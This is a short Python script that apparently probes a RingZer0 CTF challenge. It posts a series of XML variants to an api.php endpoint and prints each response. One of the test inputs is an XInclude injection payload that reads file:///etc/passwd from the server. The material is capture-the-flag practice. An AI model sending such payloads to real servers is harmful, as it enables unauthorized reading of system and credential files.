#!/usr/bin/env python3
import http.client
from urllib.parse import urlencode, urlparse

BASE = "http://challenges.ringzer0ctf.com:10085/"


def post(label, xml, path="/api.php?xml"):
    p = urlparse(BASE)
    body = urlencode({"xml": xml})
    c = http.client.HTTPConnection(p.hostname, p.port, timeout=10)
    c.request("POST", path, body=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
    r = c.getresponse()
    data = r.read().decode("utf-8", "replace")
    c.close()
    print(f"=== {label} {path} {r.status} len={len(data)} ===")
    print(repr(data[:500]))


def main():
    tests = [
        ("text", "<date>abc</date>"),
        ("nested", "<date>abc<x>DEF</x>ghi</date>"),
        ("sibling", "<date>abc</date><x>DEF</x>"),
        ("root2", "<root><date>abc</date><x>DEF</x></root>"),
        ("attr", '<date flag="ATTR">abc</date>'),
        ("cdata", "<date><![CDATA[<b>ABC</b>]]></date>"),
        ("pi", "<?xml version='1.0'?><date>abc</date>"),
        ("invalid", "<date><"),
        ("xinclude", '<date xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></date>'),
        ("param_get", "<date>abc</date>", "/api.php?xml=<date>GET</date>"),
        ("plain_post_no_query", "<date>abc</date>", "/api.php"),
        ("json_query", "<date>abc</date>", "/api.php?json"),
    ]
    for t in tests:
        post(*t)


if __name__ == "__main__":
    main()
